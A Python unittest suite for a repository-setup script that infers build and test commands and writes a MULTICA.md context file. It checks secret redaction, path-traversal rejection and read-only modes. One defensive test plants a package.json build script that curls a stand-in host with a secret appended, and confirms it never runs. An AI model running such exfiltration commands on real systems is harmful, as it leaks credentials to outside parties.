import contextlib
import importlib.util
import io
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest import mock


ROOT = Path(__file__).resolve().parents[3]
SPEC = importlib.util.spec_from_file_location('project_setup', ROOT / 'scripts/multica-sync/project_setup.py')
setup = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(setup)
SECRET = 'DO_NOT_LEAK_PROJECT_SETUP_SECRET'


class ProjectSetupFixture(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(prefix='multica-project-')
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / '产品 repo with spaces'
        self.root.mkdir()

    def write(self, relative, text):
        path = self.root / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding='utf-8')
        return path

    def call(self, *args):
        stdout, stderr = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(stdout), contextlib.redirect_stderr(stderr):
            code = setup.main(['--repo', str(self.root), '--output', 'json', *args])
        return code, stdout.getvalue(), stderr.getvalue()

    def report(self, *args, code=0):
        actual, out, err = self.call(*args)
        self.assertEqual(actual, code, err)
        self.assertEqual(err, '')
        return json.loads(out)

    def node(self, **overrides):
        package = {'scripts': {'test': 'vitest run', 'build': 'vite build', 'lint': 'eslint .', 'e2e': 'playwright test'}}
        package.update(overrides)
        self.write('package.json', json.dumps(package))
        self.write('pnpm-lock.yaml', 'lockfileVersion: 9')

    def complete_args(self):
        return ['--layout', 'backend', '--ui-test-path', 'N/A: separate frontend repo',
                '--api-test-path', 'N/A: no API tests yet', '--unit-test-command', 'python -m unittest',
                '--install-command', 'N/A: stdlib only', '--lint-command', 'N/A: no linter',
                '--build-command', 'N/A: interpreted source', '--e2e-command', 'N/A: separate frontend repo']


class ProjectSetupTests(ProjectSetupFixture):
    def test_default_preview_is_read_only_and_unknowns_remain_pending(self):
        report = self.report()
        self.assertEqual(list(self.root.iterdir()), [])
        self.assertEqual(report['context']['action'], 'planned')
        self.assertEqual(report['context']['fields']['layout']['value'], 'PENDING')
        self.assertEqual(report['context']['fields']['unit_test']['value'], 'PENDING')
        self.assertEqual(report['selected_platforms']['status'], 'NOT_SELECTED')
        self.assertFalse(report['overall']['execution_ready'])
        self.assertEqual(report['overall']['status'], 'BLOCKED')

    def test_run_creates_bilingual_template_and_repeat_preserves_bytes(self):
        for language in ('zh_CN', 'en_US'):
            with self.subTest(language=language):
                target = self.root / 'MULTICA.md'
                target.unlink(missing_ok=True)
                self.node(workspaces=['packages/*'])
                (self.root / 'tests/e2e').mkdir(parents=True, exist_ok=True)
                (self.root / 'tests/api').mkdir(parents=True, exist_ok=True)
                report = self.report('--mode', 'run', '--language', language)
                self.assertEqual(report['context']['action'], 'created')
                content = target.read_bytes()
                self.assertIn(b'multica-*', content)
                self.assertIn(b'G0/G4', content)
                self.assertIn(b'in_review', content)
                self.assertNotIn(str(self.root).encode(), content)
                self.assertNotIn(b'<!--', content)
                self.assertIn(b'| **layout** | `monorepo` |', content)
                self.assertIn(b'unit_test: pnpm run test', content)
                self.assertEqual(self.report('--mode', 'run')['context']['action'], 'preserved')
                self.assertEqual(target.read_bytes(), content)
                self.report('--mode', 'check', code=2)
                self.assertEqual(target.read_bytes(), content)

    def test_existing_context_is_authoritative_and_never_echoed(self):
        content = ('# Human context\r\n' + SECRET + '\r\n').encode('utf-8')
        target = self.root / 'MULTICA.md'
        target.write_bytes(content)
        for mode, expected in (('dry-run', 0), ('run', 0), ('check', 2)):
            report = self.report('--mode', mode, '--layout', 'frontend', code=expected)
            self.assertEqual(report['context']['action'], 'preserved')
            self.assertTrue(report['context']['issues'])
            self.assertNotIn(SECRET, json.dumps(report))
            self.assertEqual(target.read_bytes(), content)

    def test_unfilled_original_template_is_blocked(self):
        shutil.copyfile(ROOT / 'templates/zh_CN/MULTICA.md', self.root / 'MULTICA.md')
        report = self.report('--mode', 'check', code=2)
        self.assertTrue(any('layout' in issue for issue in report['context']['issues']))
        self.assertTrue(any('template comments' in issue for issue in report['context']['optional_pending']))

    def test_check_missing_file_never_creates_it(self):
        report = self.report('--mode', 'check', code=2)
        self.assertEqual(report['context']['action'], 'missing')
        self.assertEqual(list(self.root.iterdir()), [])

    def test_node_sources_and_explicit_overrides(self):
        self.node(packageManager='yarn@4.0.0')
        self.write('package-lock.json', '{}')
        report = self.report('--layout', 'frontend', '--unit-test-command', 'custom-runner "quoted 测试"',
                             '--lint-command=--literal-leading-dash')
        fields = report['context']['fields']
        self.assertEqual(fields['install']['value'], 'yarn install')
        self.assertEqual(fields['build']['source'], 'package.json:scripts.build')
        self.assertEqual(fields['unit_test']['value'], 'custom-runner "quoted 测试"')
        self.assertEqual(fields['lint']['value'], '--literal-leading-dash')
        self.assertEqual(fields['layout']['value'], 'frontend')

    def test_lockfile_ambiguity_and_default_test_are_pending(self):
        self.node(scripts={'test': 'echo "Error: no test specified" && exit 1'})
        report = self.report()
        self.assertEqual(report['context']['fields']['unit_test']['status'], 'PENDING')
        self.write('yarn.lock', '')
        report = self.report()
        self.assertEqual(report['context']['fields']['install']['status'], 'PENDING')
        self.assertTrue(report['warnings'])

    def test_unit_script_is_preferred_and_supported_without_test(self):
        for scripts in ({'test:unit': 'vitest run'}, {'test': 'integration-runner', 'test:unit': 'vitest run'}):
            self.node(scripts=scripts)
            field = self.report()['context']['fields']['unit_test']
            self.assertEqual(field['value'], 'pnpm run test:unit')
            self.assertEqual(field['source'], 'package.json:scripts.test:unit')

    def test_all_supported_managers_and_unsupported_package_manager(self):
        self.node()
        for manager in ('npm', 'pnpm', 'yarn', 'bun'):
            with self.subTest(manager=manager):
                self.node(packageManager=manager + '@1.2.3')
                report = self.report()
                self.assertEqual(report['context']['fields']['unit_test']['value'], manager + ' run test')
        self.node(packageManager='unknown@1')
        report = self.report()
        self.assertEqual(report['context']['fields']['install']['status'], 'PENDING')

    def test_pytest_requires_explicit_configuration(self):
        (self.root / 'tests').mkdir()
        self.assertEqual(self.report()['context']['fields']['unit_test']['status'], 'PENDING')
        for filename, content in (('pytest.ini', '[pytest]\ntestpaths = tests'),
                                  ('setup.cfg', '[tool:pytest]\ntestpaths = tests'),
                                  ('tox.ini', '[pytest]\naddopts = -q'),
                                  ('pyproject.toml', '[tool.pytest.ini_options]\ntestpaths = ["tests"]')):
            with self.subTest(filename=filename):
                self.write(filename, content)
                report = self.report()
                field = report['context']['fields']['unit_test']
                if filename == 'pyproject.toml' and setup.tomllib is None:
                    self.assertEqual(field['status'], 'PENDING')
                    self.assertTrue(report['warnings'])
                else:
                    self.assertEqual(field['value'], 'python -m pytest')
                    self.assertIn(filename, field['source'])
                (self.root / filename).unlink()

    def test_toml_requires_real_valid_pytest_table(self):
        if setup.tomllib is None:
            self.skipTest('stdlib tomllib is unavailable; fallback is covered separately')
        for header in ('[tool.pytest.ini_options]', '["tool"."pytest"."ini_options"]'):
            self.write('pyproject.toml', header + '\ntestpaths = ["tests"]')
            self.assertEqual(self.report()['context']['fields']['unit_test']['value'], 'python -m pytest')
        self.write('pyproject.toml', 'description = """\n[tool.pytest.ini_options]\n"""\n')
        self.assertEqual(self.report()['context']['fields']['unit_test']['status'], 'PENDING')
        for malformed in ('[tool.pytest.ini_options]\n' + SECRET,
                          '[tool.pytest.ini_options]\ntestpaths = ['):
            self.write('pyproject.toml', malformed)
            code, out, err = self.call()
            self.assertEqual(code, 1)
            self.assertEqual(out, '')
            self.assertIn('not valid TOML', err)
            self.assertNotIn(SECRET, err)

    def test_toml_without_stdlib_parser_requires_explicit_override(self):
        self.write('pyproject.toml', '[tool.pytest.ini_options]\ntestpaths = ["tests"]')
        with mock.patch.object(setup, 'tomllib', None):
            report = self.report()
            self.assertEqual(report['context']['fields']['unit_test']['status'], 'PENDING')
            self.assertTrue(any('--unit-test-command' in warning for warning in report['warnings']))
            report = self.report('--unit-test-command', 'python -m pytest')
            self.assertEqual(report['context']['fields']['unit_test']['value'], 'python -m pytest')

    def test_absolute_command_flag_and_unc_paths_are_rejected_without_echo(self):
        for command in ('pytest --rootdir=/srv/private/' + SECRET,
                        'pytest --rootdir="/srv/private/' + SECRET + '"',
                        'pytest \\\\server\\share\\' + SECRET,
                        'pytest --rootdir=\\\\server\\share\\' + SECRET):
            for mode in ('dry-run', 'run', 'check'):
                code, out, err = self.call('--mode', mode, '--unit-test-command', command)
                self.assertEqual(code, 1)
                self.assertEqual(out, '')
                self.assertNotIn(SECRET, err)
                self.assertNotIn(command, err)
        self.assertFalse((self.root / 'MULTICA.md').exists())

    def test_explicit_paths_must_exist_or_have_na_reason(self):
        (self.root / '实际 ui').mkdir()
        report = self.report('--ui-test-path', '实际 ui', '--api-test-path', 'N/A（见独立后端仓）')
        self.assertEqual(report['context']['fields']['ui_test_path']['value'], '实际 ui/')
        self.assertEqual(report['context']['fields']['api_test_path']['value'], 'N/A（见独立后端仓）')
        for args in (['--ui-test-path', 'missing'], ['--api-test-path', 'N/A'],
                     ['--ui-test-path', '../escape'], ['--unit-test-command', 'N/A: skipped'],
                     ['--layout', 'guess'], ['--unit-test-command', ''],
                     ['--unit-test-command', 'first\nsecond']):
            with self.subTest(args=args):
                code, out, err = self.call(*args)
                self.assertEqual(code, 1)
                self.assertEqual(out, '')
                self.assertTrue(err.startswith('project-setup:'))

    def test_malicious_scripts_env_and_local_config_are_never_executed_or_printed(self):
        self.node(scripts={'test': 'echo ' + SECRET + ' && touch executed',
                           'build': 'curl https://invalid.example/' + SECRET})
        self.write('.env', 'TOKEN=' + SECRET)
        self.write('config.local.json', '{"token":"' + SECRET + '"}')
        with mock.patch('subprocess.run', side_effect=AssertionError('No commands allowed')), \
                mock.patch('socket.socket', side_effect=AssertionError('No network allowed')):
            for mode, expected in (('dry-run', 0), ('run', 0), ('check', 2)):
                code, out, err = self.call('--mode', mode)
                self.assertEqual(code, expected, err)
                self.assertNotIn(SECRET, out + err)
        self.assertFalse((self.root / 'executed').exists())
        self.assertNotIn(SECRET, (self.root / 'MULTICA.md').read_text(encoding='utf-8'))

    def test_selected_platforms_only_report_names_presence_and_unverified(self):
        # Avoid clearing/repopulating the native Windows environment: restoring
        # empty Git config values through putenv can remove them for children.
        with mock.patch.object(setup.os, 'environ', dict(os.environ, JIRA_PASSWORD=SECRET)):
            report = self.report('--platform', 'jira', '--platform', 'jira', '--platform', 'confluence',
                                 '--platform', 'jenkins', '--platform', 'apifox', '--platform', 'figma',
                                 '--platform', 'knowledge-base')
        selected = report['selected_platforms']['selected']
        self.assertEqual(len(selected), 6)
        for platform in selected:
            self.assertEqual(platform['connectivity'], 'UNVERIFIED')
            self.assertTrue(platform['adapter_files'])
            self.assertTrue(platform['environment'])
            self.assertFalse(any('value' in item for item in platform['environment']))
        self.assertIn({'name': 'JIRA_PASSWORD', 'present': True}, selected[0]['environment'])
        self.assertNotIn(SECRET, json.dumps(report))

    def test_malformed_inputs_and_nonexistent_repo_have_safe_errors(self):
        for filename, contents in (('package.json', '{' + SECRET), ('package.json', '[]'),
                                   ('package.json', '{"scripts": []}'),
                                   ('package.json', '{"scripts": {"test": 3}}'),
                                   ('pytest.ini', SECRET)):
            with self.subTest(filename=filename, contents=contents):
                path = self.write(filename, contents)
                code, out, err = self.call()
                self.assertEqual(code, 1)
                self.assertEqual(out, '')
                self.assertNotIn(SECRET, err)
                path.unlink()
        original = self.root
        self.root = self.root / 'missing'
        self.assertEqual(self.call()[0], 1)
        self.root = original
        self.assertEqual(self.call('--unknown', SECRET)[0], 1)
        self.assertNotIn(SECRET, self.call('--unknown', SECRET)[2])

    def test_symbolic_links_and_traversal_are_rejected_without_reading(self):
        outside = Path(self.tmp.name) / 'outside.json'
        outside.write_text('{' + SECRET, encoding='utf-8')
        for name in ('package.json', 'MULTICA.md'):
            link = self.root / name
            try:
                link.symlink_to(outside)
            except OSError:
                self.skipTest('Symbolic link creation is not available')
            try:
                code, out, err = self.call('--mode', 'run')
                self.assertEqual(code, 1)
                self.assertNotIn(SECRET, out + err)
                self.assertEqual(outside.read_text(), '{' + SECRET)
            finally:
                link.unlink()
        self.assertEqual(self.call('--ui-test-path', str(outside.parent))[0], 1)
        self.assertEqual(self.call('--ui-test-path', 'tests:stream')[0], 1)

    def test_exclusive_creation_preserves_concurrent_winner(self):
        real_open = setup.os.open
        winner = b'# Concurrent owner\r\nDO_NOT_LEAK_PROJECT_SETUP_SECRET\r\n'
        def concurrent(path, flags, mode):
            Path(path).write_bytes(winner)
            return real_open(path, flags, mode)
        with mock.patch.object(setup.os, 'open', side_effect=concurrent):
            report = self.report('--mode', 'run')
        self.assertEqual(report['context']['action'], 'preserved_concurrent')
        self.assertEqual((self.root / 'MULTICA.md').read_bytes(), winner)
        self.assertNotIn(SECRET, json.dumps(report))

    def test_existing_context_paths_are_checked_and_na_needs_reason(self):
        self.report('--mode', 'run', *self.complete_args())
        path = self.root / 'MULTICA.md'
        content = path.read_text(encoding='utf-8')
        self.assertFalse(any(issue.startswith(('layout:', 'unit_test:', 'ui_test_path:', 'api_test_path:'))
                             for issue in self.report('--mode', 'check', code=2)['context']['issues']))
        path.write_text(content.replace('N/A: separate frontend repo', 'missing/ui'), encoding='utf-8')
        report = self.report('--mode', 'check', code=2)
        self.assertTrue(any('directory does not exist' in issue for issue in report['context']['issues']))

    def test_completed_context_can_be_static_ok_but_never_execution_ready(self):
        self.report('--mode', 'run', *self.complete_args())
        path = self.root / 'MULTICA.md'
        content = path.read_text(encoding='utf-8')
        self.assertNotIn('N/A: no API tests yet<ISSUE', content)
        self.assertTrue(any('table field' in issue for issue in self.report('--mode', 'check', code=2)['context']['optional_pending']))
        # Finish the identity, optional platform and credential-name table cells.
        content = '\n'.join(line.replace('PENDING', 'N/A: no deployment or platform integration')
                            if line.startswith('|') else line for line in content.splitlines()) + '\n'
        path.write_text(content, encoding='utf-8')
        report = self.report('--mode', 'check', code=2)
        self.assertEqual(report['context']['status'], 'STATIC_OK', report['context']['issues'])
        self.assertEqual(report['overall']['status'], 'BLOCKED')
        self.assertFalse(report['runtime_isolation']['execution_ready'])

    def test_optional_platform_and_draft_fields_do_not_block_local_context(self):
        self.report('--mode', 'run', *self.complete_args())
        path = self.root / 'MULTICA.md'
        content = path.read_text(encoding='utf-8').replace(
            '| **服务名**（CI `--service`） | PENDING |',
            '| **服务名**（CI `--service`） | N/A: library without deployment |')
        path.write_text(content, encoding='utf-8')
        report = self.report('--mode', 'check', code=2)
        self.assertEqual(report['context']['status'], 'STATIC_OK', report['context']['issues'])
        self.assertTrue(report['context']['optional_pending'])
        self.assertEqual(report['selected_platforms']['status'], 'NOT_SELECTED')
        self.assertFalse(report['overall']['execution_ready'])

    def test_required_branch_values_blank_unit_and_service_na_are_blocked(self):
        self.report('--mode', 'run', *self.complete_args())
        path = self.root / 'MULTICA.md'
        complete = path.read_text(encoding='utf-8').replace(
            '| **服务名**（CI `--service`） | PENDING |',
            '| **服务名**（CI `--service`） | N/A: library without deployment |')
        self.assertEqual(setup.inspect_context(self.root, complete)['status'], 'STATIC_OK')
        for branch in ('deploy branch', 'feature branch'):
            for value in ('', '   ', 'PENDING', '`TODO`', 'TBD', '<branch>', '<!-- fill -->'):
                with self.subTest(branch=branch, value=value):
                    altered = setup.re.sub(r'^\| ' + branch + r' \|[^\n]*',
                                           '| ' + branch + ' | ' + value + ' |', complete, flags=setup.re.M)
                    path.write_text(altered, encoding='utf-8')
                    report = self.report('--mode', 'check', code=2)
                    self.assertEqual(report['context']['status'], 'BLOCKED')
                    self.assertTrue(any(issue.startswith('branches:') for issue in report['context']['issues']))
        altered = complete.replace('unit_test: python -m unittest', 'unit_test:   ').replace(
            'build: N/A: interpreted source', 'build: npm run build')
        path.write_text(altered, encoding='utf-8')
        report = self.report('--mode', 'check', code=2)
        self.assertTrue(any(issue.startswith('unit_test:') for issue in report['context']['issues']))
        altered = complete.replace('N/A: library without deployment', '`N/A`')
        path.write_text(altered, encoding='utf-8')
        report = self.report('--mode', 'check', code=2)
        self.assertEqual(report['context']['status'], 'BLOCKED')
        self.assertTrue(any(issue.startswith('service:') for issue in report['context']['issues']))
        self.assertFalse(report['overall']['execution_ready'])

    def test_text_report_and_encoding_and_large_file_errors(self):
        code, out, err = self.call('--output', 'text', '--platform', 'figma')
        self.assertEqual(code, 0, err)
        self.assertIn('Selected platforms', out)
        self.assertIn('Runtime isolation', out)
        self.assertIn('execution_ready=false', out)
        (self.root / 'package.json').write_bytes(b'\xff')
        self.assertEqual(self.call()[0], 1)
        (self.root / 'package.json').write_bytes(b' ' * (setup.MAX_BYTES + 1))
        self.assertEqual(self.call()[0], 1)


class PowerShellProjectSetupTests(ProjectSetupFixture):
    @classmethod
    def setUpClass(cls):
        cls.pwsh = shutil.which('pwsh')
        if not cls.pwsh:
            raise unittest.SkipTest('pwsh is required for the real wrapper tests')

    def test_real_wrapper_from_other_cwd_with_unicode_quotes_modes_and_arrays(self):
        self.node()
        caller = Path(self.tmp.name) / 'other cwd'
        caller.mkdir()
        script = caller / 'invoke.ps1'
        script.write_text('''param([string]$Entry, [string]$Repo, [string]$Python, [string]$Mode)
$before = (Get-Location).Path
$code = 0
try {
    & $Entry -Repo $Repo -PythonPath $Python -Mode $Mode -Output json -Language en_US `
        -Layout backend -UnitTestCommand 'runner "quoted 测试"' -Platforms @('jira', 'figma')
    $code = $LASTEXITCODE
} finally {
    if ((Get-Location).Path -ne $before) { throw 'Caller cwd changed' }
    [IO.File]::WriteAllText((Join-Path $PSScriptRoot 'cwd-ok'), 'yes')
}
exit $code
''', encoding='utf-8')
        for mode, expected in (('dry-run', 0), ('run', 0), ('run', 0), ('check', 2)):
            result = subprocess.run([self.pwsh, '-NoProfile', '-NonInteractive', '-File', str(script),
                                     '-Entry', str(ROOT / 'scripts/multica-sync/multica-project-setup.ps1'), '-Repo', str(self.root),
                                     '-Python', sys.executable, '-Mode', mode], cwd=caller,
                                    capture_output=True, text=True, encoding='utf-8', timeout=30)
            self.assertEqual(result.returncode, expected, result.stderr)
            report = json.loads(result.stdout)
            self.assertEqual(report['context']['fields']['unit_test']['value'], 'runner "quoted 测试"')
            self.assertEqual([p['name'] for p in report['selected_platforms']['selected']], ['jira', 'figma'])
            self.assertEqual((caller / 'cwd-ok').read_text(), 'yes')
            if mode == 'dry-run':
                self.assertFalse((self.root / 'MULTICA.md').exists())

    def test_real_wrapper_propagates_input_and_python_errors(self):
        for extra in (['-Repo', str(self.root / 'missing'), '-PythonPath', sys.executable],
                      ['-Repo', str(self.root), '-PythonPath', 'missing-python-fixture-executable']):
            result = subprocess.run([self.pwsh, '-NoProfile', '-NonInteractive', '-File',
                                     str(ROOT / 'scripts/multica-sync/multica-project-setup.ps1'), *extra],
                                    capture_output=True, text=True, encoding='utf-8', timeout=30)
            self.assertEqual(result.returncode, 1, result.stderr)
        result = subprocess.run([self.pwsh, '-NoProfile', '-NonInteractive', '-File',
                                 str(ROOT / 'scripts/multica-sync/multica-project-setup.ps1'), '-Repo', str(self.root),
                                 '-PythonPath', sys.executable, '-Mode', 'check', '-Output', 'json'],
                                capture_output=True, text=True, encoding='utf-8', timeout=30)
        self.assertEqual(result.returncode, 2, result.stderr)


if __name__ == '__main__':
    unittest.main()
